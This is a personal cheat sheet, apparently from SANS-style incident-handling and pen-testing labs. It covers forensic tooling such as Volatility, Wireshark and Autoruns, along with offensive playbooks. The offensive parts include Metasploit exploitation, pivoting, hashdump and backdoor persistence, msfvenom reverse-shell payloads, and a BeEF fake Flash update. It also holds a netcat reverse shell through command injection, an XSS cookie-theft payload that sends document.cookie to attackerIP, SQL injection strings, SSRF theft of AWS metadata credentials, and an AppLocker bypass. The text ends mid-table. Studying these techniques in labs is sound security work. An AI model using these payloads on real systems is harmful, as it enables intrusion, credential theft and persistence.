## Volatility 3

## Obtain Volatility 3 on Linux system
`git clone https://github.com/volatilityfoundation/volatility3.git`  
`cd volatility3/`  
`python3 vol.py <commands>`  

## Volatility3 Memory Analysis commands

| Command | Description |
| -- | -- |
| vol -q -f xxx.mem windows.netscan > netscan.txt | Scan windows memory for network connections |
| vol -q -f xxx.mem -r pretty windows.pstree > pstree.txt | List process in tree, ugly output though |
| vol.py -f xxx.img -r pretty windows.pstree \| cut -d '\|' -f 1-11 > pstree-sliced.txt | List process in tree, better output but some info cut off |
| grep <pid> pstree-sliced.txt | Get entries specific to the PID |
| vol.py -f xxx.img -r pretty windows.pstree --pid \<pid> \| cut -d '\|' -f 1-11 | List entries related to the PID |
| vol -q -f xxx.mem windows.pslist > pslist.txt | List process in list |
| vol -q -f xxx.mem windows.psscan > psscan.txt | List all processes, even ended ones |
| grep -v "N/A" psscan.txt | List ended processes from psscan outputs |
| vol -q -f xxx.mem windows.cmdline > cmdline.txt | List command lines in process memory |
| vol -q -f xxx.mem windows.dlllist > dlllist.txt | List DLLs |
| vol -q -f xxx.mem windows.malfind > malfind.txt | List potential malicious content in memory. Look for PAGE_EXECUTE_READWRITE, MZ at start of file header, weird process name & weird parent process. |
| vol -q -f xxx.mem windows.filescan > filescan.txt | List files |
| for plugin in windows.netscanwindows.pstree windows.psscan windows.cmdline windows.filescan windows.dlllist windows.malfind; do vol -q -f xxx.mem $plugin; IH.$plugin.txt; done | Combine all of them to output to separate files |
| https://blog.onfvp.com/post/volatility-cheatsheet/ | Refer to this blog for vol3 cheatsheet |
  
## Volatility2 Memory Analysis commands

| Command | Description |
| -- | -- |
| volatility -f image.mem imageinfo | Get Profile of image.mem |
| volatility --info \| grep Win10 | Get all profiles related to Win10 |
| volatility --info \| grep Win2012R2 | Get all profiles related to Win Server 2012R2 |
| --profile=Win10x64_15063 | Win10 x64 10.0.15063.0 |
| --profile=Win10x86_15063 | Win10 x86 10.0.15063.0 |
| --profile=Win7SP1x64_24000 | Win7 SP1 x64 6.1.7601.24000 |
| --profile=Win7SP1x64_24000 | Win7 SP1 x64 6.1.7601.24000 |
| volatility -f image.mem --profile=x pslist | List Processes in Image |
| volatility -f image.mem –profile=x pslist | List Processes in process tree format |
| volatility -f image.mem –profile=x psscan | List Processes by scanning image for EPROCESS blocks |
| volatility -f image.mem –profile=x cmdline | List Processes Command Line Arguments |
| volatility -f image.mem –profile=x hivelist | List Registry files in memory |
| volatility -f image.mem –profile=x dumpregistry -o <virtual memory offset> –dump-dir=./ | Dump Registry files in memory (Get Virtual Address from the hivelist command first) |
| volatility -f image.mem –profile=x dlllist -p x | List specific Process DLLs and Command Line Arguments (_-p x = specific process ID_) |
| volatility -f image.mem –profile=x getsids -p x | List SIDs (primary token and user account name) used to start specific process (_-p x = specific process ID_) |
| volatility -f image.mem –profile=x procdump -p xx –dump-dir==. | Dump Process |
| volatility -f image.mem –profile=x memdump-p xx –dump-dir==. | Dump Memory Section |
| vol.py -f image.mem –profile=x malprocfind | **SIFT VM SPECIFIC:** Identify processes with potentially wrong path, parent, cmdline. Look for processes with most amounts of “false” |
| vol.py -f image.mem –profile=x pstotal –cmd –output=dot –output-file=graph.dot | **SIFT VM SPECIFIC:** Visualize processes |
| xdot graph.dot | **SIFT VM SPECIFIC:** View visualized process after above command |
| vol.py -f image.mem –profile=x -B baseline.img processbl -U 2>>error.log | **SIFT VM SPECIFIC:** Compare baseline memdump to suspect memdump, to identify processes that were present in suspect memdump, but not in baseline memdump |
| vol.py -f image.mem –profile=x -B baseline.img processbl 2>>error.log | **SIFT VM SPECIFIC:** Compare baseline memdump to suspect memdump to identify processes that were present in both baselin and suspect memdump. Look at PFound column. “True” if process can be found in baseline. False if it’s not. |
| https://github.com/volatilityfoundation/volatility/wiki/command-reference | For full list of commands, refer to the URL on the left |

## General strings memory analysis
| Command | Description |
| -- | -- |
| strings xxx.mem > strings-ASCII.txt | Extract all ASCII strings in memdump |
| strings -e l xxx.mem > strings-UL16 | Extract all Unicode 16 bit little endian strings. Its lower case L. |
| strings -e b xxx.mem > strings-UB16 | Extract all Unicode 16 bit big endian strings |
| grep -i -h 'windows\\system32\\analytics' strings*.txt \| sort -u | -i for case insensitive, -h to omit file name info |
| grep -C 5 xxx.exe dlllist.txt | -C 5 to show 5 lines of context before and after each string match |

## Autoruns
Obtain autoruns from https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns
  
Then execute it with `autorunsc.exe /accepteula -a * -c -h -s '*' -nobanner`  
-a * means all autostart entries  
-c means output as CSV  
-h means also look for image hijacks.  
-s * means also look for autostart services and non-disabled drivers.  
May need to double confirm that the switches really work as expected though, maybe -a * -c works to capture everything :)  
  
## Analyze Autoruns output in CSV
1)	Load into Timeline Explorer  
  
2)	Click on tiny Filter icon inside “Signer” column  
a.	Tick (Blanks)  
b.	Tick all that start with (Not verified)  
c.	Tick (Verified) strange publishers that aren’t major software publishers  
d.	Probably tick non-Microsoft ones to see see look look first  
e.	Do NOT skip Sysinternals! PSExec is in it!  

3)	Click on tiny Filter icon inside “Enabled” column  
a.	Tick enabled  
  
4)	Look at Services Category  
a.	Look at Entry Location, Description, Image Path and Launch String columns for strange stuff  

5)	Look at Drivers  
a.	Unsigned drivers are strange.  
b.	Take their hash and look up on VirusTotal!  

6)	Look at Tasks  
a.	Look at Image Path & Launch String for strange stuff, like .bat in C:\Windows  

7)	Look at KnownDLLs  
a.	Is a registry key, hardcodes path info for critical DLLs  
b.	Attacker could add their own DLL files for DLL Order Hijacking in here  
c.	Check Image Path to see if they’re unusual 

8)	Look at Logon  
a.	Shell Folders keys could contain links to malware to run upon user logon  
b.	Check Entry Location, Entry, Image Path and Launch String to see if there’s weird registry entries  
  
9)	Look at Explorer  
a.	EPP entries point to Microsoft Defender  
  
## Wireshark

### Wireshark Tips

- Look at Statistics > Protocol Hierarchy to get a feel of protocols in use

- Look at Statistics > Conversations to get a feel of traffic flow.

- Look at Statistics > Endpoints to look at endpoints.

- Click Ethernet + tick Name Resolution to resolve MAC addresses

### Starting Wireshark in Linux
| Command | Description |
|----|----|
| sudo wireshark \<packet name\> & | Start wireshark and load the packet |
| sudo wireshark 2\>/dev/null & | Start wireshark in the background and pipe errors into null |

### Wireshark Operators
| Operator | Description |
|---------------------|-----------------------------------------------------|
| ip.src              |                                                     |
| ip.dst              |                                                     |
| ip.addr             | Src or dst contains this IP address                 |
| tcp.srcport         |                                                     |
| tcp.dstport         |                                                     |
| tcp.port            |                                                     |
| ==                  | Equals                                              |
| &&                  | And                                                 |
| \|\|                | Or                                                  |
| !                   | Not                                                 |
| !=                  | not equal                                           |
| \>                  | Greater than                                        |
| \<                  | Less than                                           |
| \>=                 | Greater than or equal                               |
| \<=                 | Less than or equal                                  |
| ()                  | Parantheses                                         |
| contains            | Example, sip.To contains “a1762”                    |
| matches             | Example, http.host matches “acme\\.(org\|com\|net)” |
| dns                 | Filter for dns                                      |
| ftp.response        | Filter for FTP response                             |
| ip.fragment.overlap | Filter for ip fragment overlap                      |
| udp.checksum_bad    | Filter for UDP packets with bad checksum            |

### Wireshark Example Queries
| Description | Query |
|----|----|
| Filter DNS query contains string | dns.qry.name contains “string” |
| Filter for all ARP requests | arp.opcode == 1 |
| Filter ICMP echo reply with padded lengths | icmp.type == 0 && ip.len \< 46 for icmp echo |
| Filter for DNS query name with regex | dns.qry.name matches "^evil" |
| Filter out internal IP range | ip.dst != 10.0.0.0/8 && ip.dst != 172.16.0.0/12 && ip.dst != 192.168.0.0/16 |

### ModBus in Wireshark

- Filter for ModBus writes with the query modbus.func_code == 5 

### Useful Functions

<table>
<colgroup>
<col style="width: 34%" />
<col style="width: 65%" />
</colgroup>
<thead>
<tr>
<th>File &gt; Export Objects &gt; Protocol</th>
<th>Export files from specific protocol</th>
</tr>
</thead>
<tbody>
<tr>
<td>Edit &gt; Preferences &gt; Protocols &gt; TLS &gt; Pre Master Secret
log</td>
<td>Decrypt TLS sessions with a key log file</td>
</tr>
<tr>
<td>Analyze &gt; Display Filter Expression</td>
<td>Scroll to ipv4 and see the filters available !</td>
</tr>
<tr>
<td>Statistics &gt; Conversations</td>
<td>View traffic in summarized detail</td>
</tr>
<tr>
<td>Statistics &gt; Endpoints</td>
<td>View endpoints in table format</td>
</tr>
<tr>
<td>Statistics &gt; Packet Length</td>
<td>To look for out of the ordinary packet sizes</td>
</tr>
<tr>
<td>Packet List</td>
<td><p>If you follow TCP or HTTP stream, and content is URL encoded</p>
<p>Look into the Packet details instead, it should not be encoded in
there.</p></td>
</tr>
</tbody>
</table>

### Filtering out packets based on time
To filter out packets based on seconds since beginning of packet capture:
1. View > Time Display Format > Seconds since Beginning of Capture
2. Filter query > frame.time_relative >= xxx.xxxx

## Metasploit

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th>msfconsole -q</th>
<th>Launch msfconsole quietly</th>
</tr>
</thead>
<tbody>
<tr>
<td>search type:exploit psexec</td>
<td>Search for psexec exploits</td>
</tr>
<tr>
<td>search type:payload windows</td>
<td>Search for windows payloads</td>
</tr>
<tr>
<td>info exploit/windows/smb/psexec</td>
<td>Get info on psexex payload</td>
</tr>
<tr>
<td>use exploit/windows/smb/psexec</td>
<td></td>
</tr>
<tr>
<td>set PAYLOAD windows/meterpreter/reverse_tcp</td>
<td></td>
</tr>
<tr>
<td>show options</td>
<td></td>
</tr>
<tr>
<td>set RHOSTS targetIP</td>
<td></td>
</tr>
<tr>
<td>set LHOST attackerIP</td>
<td></td>
</tr>
<tr>
<td><p>set SMBUser username</p>
<p>set SMBPass password</p></td>
<td></td>
</tr>
<tr>
<td>exploit</td>
<td></td>
</tr>
<tr>
<td>background</td>
<td>Background current session</td>
</tr>
<tr>
<td>sessions</td>
<td>View all backgrounded sessions</td>
</tr>
<tr>
<td>sessions 1</td>
<td>Move to session 1</td>
</tr>
<tr>
<td>sessions -k 1</td>
<td>Kill session 1</td>
</tr>
<tr>
<td>jobs</td>
<td>Show running jobs (like SOCKS proxy)</td>
</tr>
<tr>
<td>execute -if systeminfo</td>
<td><p>-i to interact with process after creating it to observe output
of command</p>
<p>-f to specify command to run</p>
<p>systeminfo is cmd command</p></td>
</tr>
<tr>
<td><p>getuid</p>
<p>ps</p>
<p>getpid</p>
<p>ps</p>
<p>migrate -N lsass.exe</p>
<p>hashdump</p></td>
<td></td>
</tr>
</tbody>
</table>

## Pivoting with Metasploit

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>msfconsole -q</p>
<p>use multi/ssh/sshexec</p>
<p>set RHOSTS</p>
<p>set USERNAME</p>
<p>set PASSWORD</p>
<p>set LHOST eth0</p>
<p>exploit</p>
<p>background</p>
<p>route add 172.40.0.0 255.255.255.0 1</p>
<p>sessions 1</p></td>
<td><p>After getting foothold on a machine, then set a route to
172.40.0.0/24 on background session 1</p>
<p>This will allow attacker to pivot through victim</p></td>
</tr>
<tr>
<td><p>use auxiliary/scanner/portscan/tcp</p>
<p>set RHOSTS 172.40.0.3-20</p>
<p>set PORTS 80,443,8000,8080</p>
<p>run</p></td>
<td>Scanning pivot victims after setting route to pivot to 172.40
network</td>
</tr>
<tr>
<td><p>use auxiliary/scanner/http/http_header</p>
<p>set RHOSTS 172.40.0.10</p>
<p>run</p></td>
<td>Scanning pivot victims web servers after setting route to pivot to
172.40 network</td>
</tr>
<tr>
<td><p>search drupal</p>
<p>use exploit/multi/http/drupal_drupageddon</p>
<p>set RHOSTS 172.40.0.10</p>
<p>set LHOST eth0</p>
<p>exploit</p></td>
<td>Exploit web server after setting route to pivot to 172.40
network</td>
</tr>
<tr>
<td><p>use auxiliary/server/socks_proxy</p>
<p>set SRVHOST 127.0.0.1</p>
<p>run</p>
<p>In FireFox, set SOCKS proxy to 127.0.0.1:1080</p>
<p>Do not set any other proxy settings</p>
<p>Then browse to 172.40.x.x website.</p></td>
<td>To setup SOCKS proxy after setting route to pivot to 172.40
network</td>
</tr>
</tbody>
</table>

## Persistence with Metasploit

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>msfconsole -q</p>
<p>use exploit/windows/smb/psexec</p>
<p>set PAYLOAD windows/meterpreter/reverse_tcp</p>
<p>set RHOST x.x.x.x</p>
<p>set SMBUSER username</p>
<p>set SMBPASS password</p>
<p>set LHOST attackerIP</p>
<p>exploit</p></td>
<td>Get foothold on machine</td>
</tr>
<tr>
<td><p>execute -if “net user /add investigator P@ssw0rd”</p>
<p>execute -if “net localgroup Administrators /add investigator”</p>
<p>OR</p>
<p>shell</p>
<p>net user /add investigator P@ssw0rd</p>
<p>net localgroup Administrators /add investigator</p></td>
<td>Get foothold then set <strong>user persistence</strong></td>
</tr>
<tr>
<td><p>background</p>
<p>search type:exploit persist service</p>
<p>use exploit/windows/local/persistence_service</p>
<p>set session 1</p>
<p>set remote_exe_name AutoUpdate.exe</p>
<p>set service_name AdobeUpdate</p>
<p>set service_description “Adobe Update”</p>
<p>set LHOST attackerIP</p>
<p>Reboot victim machine then</p>
<p>use exploit/multi/handler</p>
<p>set payload windows/meterpreter/reverse_tcp</p>
<p>set LHOST attackerIP</p>
<p>exploit</p></td>
<td>Get foothold then set <strong>service persistence</strong></td>
</tr>
<tr>
<td><p><strong>Part 1) Bypass UAC</strong></p>
<p>migrate -N explorer.exe</p>
<p>background</p>
<p>use exploit/windows/local/bypassuac_injection</p>
<p>set LHOST attackerIP</p>
<p>set session 1</p>
<p>run</p>
<p><strong>Part 2) Get WMI Persistence</strong></p>
<p>background</p>
<p>use exploit/windows/local/wmi_persistence</p>
<p>set session 2</p>
<p>set LHOST attackerIP</p>
<p>set username_trigger mssqladmin</p>
<p>run</p>
<p><strong>Part 3) Setup listener</strong></p>
<p>Reboot victim machine</p>
<p>set payload windows/meterpreter/reverse_tcp</p>
<p>set LHOST 10.10.75.1</p>
<p>run</p>
<p><strong>Part 4) Trigger WMI persistence</strong></p>
<p>On attacker machine go to a normal shell</p>
<p>smbclient //victimIP/C$ -U mssqladmin%wrongpassword</p></td>
<td><p>Get foothold then set WMI Event Persistence</p>
<p>After using bypassuac_injection, you’ll get a second meterpreter
session, which will use for WMI persistence</p></td>
</tr>
</tbody>
</table>

## Msfvenom 

msfvenom -p windows/x64/exec CMD="cmd.exe /c start cmd.exe" -f exe -o
payload.exe

msfvenom -a x86 --platform Windows -p windows/meterpreter/reverse_tcp
lhost=attackerIP lport=4444 -f exe -o /tmp/flash.exe

## Hayabusa Log Inspection 

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>cd C:\tools\hayabusa</p>
<p>.\hayabusa csv-timeline -o metasploit-psexec.csv</p>
<p>Choose All event and alert rules, then accept all the default options
by pressing Enter</p></td>
<td></td>
</tr>
<tr>
<td>Import-Csv -Path .\metasploit-psexec.csv | Where-Object -Property
Level -Cin “crit”,”high” | Select-Object Timestamp,Level,RuleTitle</td>
<td>Hayabusa might incorrectly attribute Metasploit attack as Cobalt
Strike, so its important to look closer.</td>
</tr>
</tbody>
</table>

## BeEF

<table>
<colgroup>
<col style="width: 48%" />
<col style="width: 51%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p><u>Console tab 1</u></p>
<p>msfvenom -a x86 --platform Windows -p windows/meterpreter/reverse_tcp
lhost=attackerIP lport=4444 -f exe -o /tmp/flash.exe</p>
<p>cd /tmp</p>
<p>python3 -m http.server</p>
<p><u>Console tab 2</u></p>
<p>Msfconsole -q</p>
<p>Use exploit/multi/handler</p>
<p>set PAYLOAD windows/meterpreter/reverse_tcp</p>
<p>set LHOST attackerIP</p>
<p>exploit</p>
<p><u>Console tab 3</u></p>
<p>beef</p></td>
<td><p>This is to prep for beef, do it in order</p>
<p>After beef prep, use victim to browse to website</p>
<p>Once victim has browsed to website &gt; navigate to victim on left
pane &gt; click on victim</p>
<p>Then click commands &gt; Social Engineering &gt; Fake Flash
Update</p>
<p>Modify Custom Payload URI to your python3 server
http://attackerIP:8000/flash.exe</p></td>
</tr>
</tbody>
</table>

## ffuf

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>ffuf -w wordlist.txt -u http://support.test.com/FUZZ</td>
<td><p>Basic forced browse</p>
<p>Access URLs with curl -v after that.</p></td>
</tr>
<tr>
<td>seq -w 0 0010 | ffuf -w - -u
http://support.test.com/chatlogs/chatlog-FUZZ.txt -fc 500</td>
<td><p>IDOR chatlog-xxxx.txt</p>
<p>And filter out HTTP 500 with -fc</p></td>
</tr>
<tr>
<td><p>ffuf -w wordlist.txt</p>
<p>-X POST</p>
<p>-d “username=admin\&amp;password=FUZZ”</p>
<p>-u https://target/login.php</p>
<p>-H “Content-Type: application/json”</p>
<p>-fc 401</p></td>
<td><p>Brute force password via POST request</p>
<p>And filter out HTTP 401 with -fc</p></td>
</tr>
</tbody>
</table>

grep /labs/forcedbrowsing/httpresponsecodes.md to get meaning of HTTP
status codes

## IDOR Prep

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>seq 0 10</td>
<td><p>Get a running list of numbers from 0 to 10</p>
<p>Used in Linux</p></td>
</tr>
<tr>
<td>seq -w 0 0010</td>
<td><p>Get running list of numbers from 0000 to 0010</p>
<p>Used in Linux</p></td>
</tr>
<tr>
<td><p>$numbers = 0..10</p>
<p>$numbers</p></td>
<td><p>Get running list of numbers from 0 to 10</p>
<p>Used in powershell</p></td>
</tr>
<tr>
<td><p>for ($i = 0; $i -le 5; $i++)</p>
<p>{</p>
<p>"{0:D4}" -f $i</p>
<p>}</p></td>
<td><p>Get running list of numbers from 0000 to 0010</p>
<p>Change D value to add more/less 0s</p>
<p>Used in powershell</p></td>
</tr>
<tr>
<td></td>
<td><p>Upload a file, then try to download it</p>
<p>See if filename has changed, then ffuf to idor the filename!</p>
<p>File extension might be .pdf, .docx, get creative.</p></td>
</tr>
</tbody>
</table>

## Command Injection Prep

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>-z; id</p>
<p>-z&amp;&amp; id</p>
<p>-z|| id</p></td>
<td>Put in content before the symbols too</td>
</tr>
<tr>
<td>-z || which nc</td>
<td>Find where NC</td>
</tr>
<tr>
<td><p>nc -lvnp 4444</p>
<p>-z || nc attackerIP 4444 -e /bin/bash</p>
<p>If you want interactive</p>
<p>python -c ‘import pty;pty.spawn('/bin/bash')’</p>
<p>OR</p>
<p>python3 -c ‘import pty;pty.spawn("/bin/bash")'</p>
<p>THEN</p>
<p>export TERM=xterm</p></td>
<td>Get reverse shell via netcat</td>
</tr>
<tr>
<td>F12 &gt; Network tab &gt; Look at API calls with input &gt; Right
click &gt; Copy as cURL command &gt; test!</td>
<td>To look for weird command injection opportunities</td>
</tr>
<tr>
<td>curl ‘http://test/api/v1/aaa?target=test;id’ | jq</td>
<td>Add | jq to clean up json output</td>
</tr>
</tbody>
</table>

## XSS Prep

<table>
<colgroup>
<col style="width: 56%" />
<col style="width: 43%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>&lt;hr&gt;</td>
<td><p>Throw in &lt;hr&gt; in input and see if it appears as a string,
or a line appears in the website</p>
<p>If line appears in website, then the input is vulnerable to
XSS</p></td>
</tr>
<tr>
<td><ol type="1">
<li><p>Setup Listener on attacker</p></li>
<li><p>Deliver malicious JS payload</p></li>
<li><p>Wait for victim to open request</p></li>
<li><p>Observe victim cookies in listener</p></li>
</ol></td>
<td><p>Steps to perform Cookie Thef Attack</p>
<p>See technical steps below</p></td>
</tr>
<tr>
<td><p><strong>SETUP LISTENER ON ATTACKER</strong></p>
<p><u>STEP 1: CREATE INDEX.PHP LISTENER</u></p>
<p>&lt;html&gt;</p>
<p>&lt;?php</p>
<p>File_put_contents(“cookies.log”, json_encode(array(</p>
<blockquote>
<p>“GET”=&gt;$_GET,</p>
<p>“POST”=&gt;$_POST,</p>
<p>“headers”=&gt;getallheaders())).”\n”</p>
<p>FILE_APPEND);</p>
</blockquote>
<p>?&gt;</p>
<p>&lt;/html&gt;</p>
<p><u>STEP 2: LAUNCH PHP WHERE INDEX.PHP IS</u></p>
<p>php -S 0.0.0.0:8080</p></td>
<td><p>Index.php is a PHP script that captures any HTTP request</p>
<p>Then start PHP web server where index.php is using</p></td>
</tr>
<tr>
<td><p><strong>DELIVER MALICIOUS JS PAYLOAD</strong></p>
<p><u>STEP 1: INPUT STORED XSS SOMEWHERE</u></p>
<p>&lt;script&gt;document.location=http://attackerIP:8080/? +
document.cookie&lt;/script&gt;</p>
<p><u>STEP 2: WAIT FOR VICTIM TO ACCESS STORED XSS</u></p></td>
<td></td>
</tr>
<tr>
<td><p><strong>USE STOLEN COOKIE</strong></p>
<p>curl http://test.com/admin -b authtoken=xxxx</p>
<p>Or try to access the admin page, then use F12 &gt; Storage &gt; input
new cookie &gt; refresh page</p></td>
<td></td>
</tr>
</tbody>
</table>

##  SQL Injection Prep

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 49%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>Test’</td>
<td>‘ at the end of input to force SQL error message</td>
</tr>
<tr>
<td><p>" or ""="</p>
<p>' OR '1'='1</p>
<p>' OR '1'='1' --</p>
<p>' OR '1'='1' #</p>
<p>' UNION SELECT null, username, password FROM users –</p></td>
<td>Input in both username and password fields</td>
</tr>
<tr>
<td>sqlmap -u “http://test.com/kb?entityid=1234&amp;search=rag”</td>
<td><p>Follow instructions in sqlmap.</p>
<p>Add the following switches to perform more stuff</p>
<p>-d &lt;databaseString&gt; to specify connection string for direct DB
connection</p>
<p><em>e.g. ‘mysql://admin:password@127.0.0.1:3306/db1’</em></p>
<p>--users to enumerate users in DB</p>
<p>--passwords to enumerate passwords in DB</p>
<p>--dbs to list databases</p>
<p>-D &lt;databasename&gt; to specify database</p>
<p>--tables to list tables</p>
<p>-T &lt;tablename&gt; to specify table</p>
<p>--dump to dump all info</p>
<p>--os-shell to get OS shell</p></td>
</tr>
</tbody>
</table>

Sqlmap might be sqlmap.py also

## SSRF Prep

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 49%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><ol type="1">
<li><p>Prepare an image</p></li>
<li><p>Host image on python web server</p></li>
<li><p>Submit form on victim web page, with form entries pointing to
attacker’s web server (http://attackerIP:8080/image.png)</p></li>
<li><p>Check python web server logs, if victim server pulls image from
you, its vulnerable to SSRF</p></li>
<li><p>Access the image on the victim server</p></li>
<li><p>In victim web page with vulnerable web form, input
file:///etc/passwd</p></li>
<li><p>Access the image again and view source, it should now show
contents of /etc/passwd</p></li>
<li><p>Consider using curl to view the image, you can clean up output
from subsequent steps using | jq</p></li>
</ol></td>
<td>Steps to test if website is vulnerable to SSRF</td>
</tr>
<tr>
<td></td>
<td>Consider changing to file:///var/www/html/index.html instead of
file:///etc/passwd</td>
</tr>
<tr>
<td>For IMDSv1</td>
<td><p>Consider changing to
http://169.254.169.254/latest/meta-data/iam/info</p>
<p>Then look at InstanceProfileArn</p>
<ul>
<li><p>Ignore the arn:aws:iam::xxxxxx</p></li>
<li><p>Just look at instance-profile/xyz</p></li>
<li><p>Copy the /xyz</p></li>
</ul>
<p>Then change to</p>
<p>http://169.254.169.254/latest/meta-data/iam/security-credentials/xyz</p></td>
</tr>
<tr>
<td>For IMDSv2</td>
<td><p><strong><u>Step 1</u></strong></p>
<p>TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H
"X-aws-ec2-metadata-token-ttl-seconds: 21600")</p>
<p><strong><u>Step 2</u></strong></p>
<p>ROLE_NAME=$(curl -H "X-aws-ec2-metadata-token: $TOKEN"
http://169.254.169.254/latest/meta-data/iam/security-credentials/)</p>
<p><strong><u>Step 3</u></strong></p>
<p>curl -H "X-aws-ec2-metadata-token: $TOKEN"
http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE_NAME</p>
<p>$ROLE_NAME could be something like “ec2-instance”</p></td>
</tr>
</tbody>
</table>

## Investigating Logs for signs of SSRF

| **Command** | **Tips** |
|----|----|
| grep -F “file:/” /var/logs/access.log | Look for file:/// |
| grep -F “169.254” /var/logs/access.log | Look for access to IMDS instance attack |

## Cloud Bucket Discovery

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 49%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>cat ~/.aws/credentials</td>
<td>Check aws credentials</td>
</tr>
<tr>
<td>aws s3 ls s3://mybucket/test/</td>
<td>List contents in bucket</td>
</tr>
<tr>
<td>aws s3 cp s3://mybucket/test.json .</td>
<td>Download test.json to the current folder with the name
“test.json”</td>
</tr>
<tr>
<td>aws s3 cp local.txt s3://mybucket</td>
<td>Upload local.txt to bucket</td>
</tr>
<tr>
<td>aws s3 sync s3://www.mybucket.com/protected roflcopter</td>
<td><p>Download all contents from S3 bucket /protected folder to
“roflcopter” folder on local machine</p>
<p>Note that full URL is used to bypass controls?</p></td>
</tr>
<tr>
<td>aws s3 cp pslist.txt s3://mybucket/</td>
<td>Upload file to bucket</td>
</tr>
<tr>
<td>/home/sec504/labs/bin/bucket_finder.rb list.txt</td>
<td><p>Ruby script to hunt for buckets based on list.txt</p>
<p>List.txt just contains</p>
<p>mybucket</p>
<p>mybucket2</p></td>
</tr>
<tr>
<td>bucket_finder.rb ~/labs/s3/bucketlist.txt 2&gt;/dev/null | grep -v
"does not exist"</td>
<td>Hunt for buckets and return only results that DO NOT contain “does
not exist”</td>
</tr>
<tr>
<td>awk ‘{print “falsimentis-“ $1}’ ~/labs/s3/permutations.txt &gt;
bucketlist2.txt</td>
<td>If you want to add “falsimentis-“ to a wordlist</td>
</tr>
<tr>
<td><p>/opt/cewl/cewl.rb -m 2 -w cewl-output.txt http://victim.com</p>
<p>cat cewl-output.txt | tr [:upper:] [:lower:] &gt;
cewl-wordlist.txt</p>
<p>awk ‘{print “falsimentis-“ $1}’ cewl-wordlist.txt &gt;
bucketlist3.txt</p>
<p>bucket_finder.rb bucketlist3.txt | grep -v “does not exist”</p></td>
<td><p>Cewl website to get wordlist</p>
<p>Convert all uppercase letters to lowercase, as buckets are all
lowercase</p>
<p>Then find buckets</p></td>
</tr>
</tbody>
</table>

## Bypass Application Whitelisting

<table>
<colgroup>
<col style="width: 62%" />
<col style="width: 37%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>(Get-AppLockerPolicy -Local).RuleCollections</td>
<td>Get applocker policies</td>
</tr>
<tr>
<td>Get-ChildItem -name csc.exe -Path C:\Windows\Microsoft.NET
-Recurse</td>
<td><p>Find csc.exe in that folder</p>
<p>Consider using installutil.exe also</p></td>
</tr>
<tr>
<td><p>msfvenom --payload windows/meterpreter/reverse_tcp
LHOST=10.10.75.1 -f csharp</p>
<p>Insert shellcode into C# code to bypass, then bring into Windows</p>
<p>msfconsole -q</p>
<p>use exploit/multi/handler</p>
<p>set payload windows/meterpreter/reverse_tcp</p>
<p>set lhost 0.0.0.0</p>
<p>set lport 4444</p>
<p>run</p>
<p>In Windows, C:\Windows\Microsoft.NET\Framework\v4.x.x\csc.exe /unsafe
/platform:x86 /out:shellcode.exe Shellcode.cs</p>
<p>C:\Windows\Microsoft.NET\Framework\v4.x.x\InstallUtil.exe /logfile=
/LogToConsole=false /U shellcode.exe</p></td>
<td><p>Create a meterpreter payload in C# shellcode format</p>
<p>Insert shellcode into template C# code</p>
<p>Start msfconsole and set it to listen</p>
<p>Compile shellcode into an EXE</p>
<p>Run EXE by “uninstalling” it</p></td>
</tr>
</tbody>
</table>

## Investigating Application Whitelist Bypass

| **Command**                                  | **Tips**               |
|----------------------------------------------|------------------------|
| (Get-AppLockerPolicy -Local).RuleCollections | Get applocker policies |

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th>Get-WinEvent -LogName ‘Microsoft-Windows-AppLocker/EXE and DLL’ |
Select-Object -First 10</th>
<th>Identify what was executed using AppLocker, only if AppLocker is
enabled!</th>
</tr>
</thead>
<tbody>
<tr>
<td>Get-WinEvent -LogName ‘Microsoft-Windows-AppLocker/EXE and DLL’ |
Where-Object -Property Id -EQ 8004</td>
<td><p>AppLocker logs blocked executables in event ID 8004</p>
<p>AppLocker logs successful EXE or DLL execution in event ID
8002</p></td>
</tr>
<tr>
<td><p>$start = Get-Date -Format ‘mm/dd/yyyy hh:mm:ss’</p>
<p>Get-WinEvent -FilterHashTable
